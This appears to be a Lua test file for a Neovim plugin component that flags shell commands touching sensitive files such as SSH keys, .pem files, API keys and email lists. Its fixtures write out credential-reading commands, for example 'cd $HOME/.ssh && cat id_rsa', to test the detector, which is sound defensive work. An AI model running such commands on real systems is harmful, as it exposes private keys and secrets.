    for _, option in ipairs({ '-i"$HOME/.ssh/id_rsa"', '-i"${HOME}/.ssh/id_rsa"', '-i"$HOME"/.ssh/id_rsa' }) do
      assert.same(expected, labels("ssh " .. option .. " host"), option)
    end
    assert.same({}, labels("cat $HOMEDIR/.ssh/id_rsa"))
    for _, folder in ipairs({ "$HOME/.ssh", '"$HOME/.ssh"', '"$HOME"/.ssh', '"${HOME}/.ssh"' }) do
      assert.same(expected["~/.ssh/id_rsa"], labels("cd " .. folder .. " && cat id_rsa").id_rsa, folder)
    end
  end)
  it("stays fast on long lines and searches no folder outside the project", function()
    vim.fn.writefile({ ("a"):rep(60000) }, "blob.txt")
    local glob, searched = vim.fn.glob, 0
    vim.fn.glob = function(...) searched = searched + 1 return glob(...) end
    finally(function() vim.fn.glob = glob end)
    local started = vim.uv.hrtime()
    assert.same({}, labels("cat blob.txt; rg --files -g '/**/*.zzz' /usr/*.x ~/**/x"))
    assert.is_true(vim.uv.hrtime() - started < 1e9)
    assert.equals(0, searched)
    labels("cat *.txt")
    assert.equals(1, searched)
  end)
  it("reads at most 200 files for one command", function()
    for i = 1, 199 do vim.fn.writefile({ "x" }, ("a%03d.txt"):format(i)) end
    vim.fn.writefile({ "x" }, "z.pem")
    assert.same({ "a file usually holding credentials" }, labels("cat a*.txt z.pem")["z.pem"])
    vim.fn.writefile({ "x" }, "a200.txt")
    assert.is_nil(labels("cat a*.txt z.pem")["z.pem"])
  end)
  it("reads no version control or dependency folder", function()
    for _, name in ipairs({ ".git", "node_modules" }) do
      vim.fn.mkdir("pkg/" .. name, "p")
      vim.fn.writefile({ "x" }, "pkg/" .. name .. "/a.pem")
    end
    assert.same({}, labels("tar czf x.tgz pkg"))
  end)
  it("counts an address that shares its local part with the previous match once", function()
    vim.fn.writefile({ "x a@b.c@d.e y" }, "chained.txt")
    vim.fn.writefile({ "first@mail.test, second@mail.test" }, "two.txt")
    assert.same({}, labels("cat chained.txt"))
    assert.same({ ["two.txt"] = { "email addresses of several people" } }, labels("cat two.txt"))
  end)
  it("globs a pattern inside a project whose path holds glob characters", function()
    for _, name in ipairs({ "proj[1]", "a{b}" }) do
      vim.fn.mkdir(dir .. "/" .. name .. "/conf", "p")
      vim.cmd.cd(vim.fn.fnameescape(dir .. "/" .. name))
      vim.fn.writefile({ 'API_KEY = "abcd1234efgh5678"' }, "conf/settings.txt")
      assert.same({ ["conf/*.txt"] = { "a credential value" } }, labels("cat conf/*.txt"), name)
    end
  end)
  it("yields through a run ctx while it scans and returns the same labels", function()
    vim.fn.mkdir("tree/a/b", "p")
    vim.fn.writefile({ 'API_KEY = "abcd1234efgh5678"' }, "tree/a/b/settings.txt")
    for i = 1, 30 do vim.fn.writefile({ "x" }, ("tree/a/f%02d.txt"):format(i)) end
    local slice = evidence.slice_ms
    evidence.slice_ms = 0
    finally(function() evidence.slice_ms = slice end)
    local yields, result, failure, co = 0, nil, nil, nil
    local function resume()
      local ok, err = coroutine.resume(co)
      if not ok then failure = err end
    end
    local ctx = { await = function(start)
      yields = yields + 1
      start(function() vim.schedule(resume) end)
      return coroutine.yield()
    end }
    co = coroutine.create(function() result = evidence.file_facts("ls tree", ctx) end)
    resume()
    assert(vim.wait(5000, function() return coroutine.status(co) == "dead" end, 5), "file_facts did not finish")
    assert.is_nil(failure)
    assert.is_true(yields >= 31, "yielded " .. yields .. " times for 31 files")
    assert.same({ { path = "tree", contains = { "a credential value" } } }, result)
  end)
end)
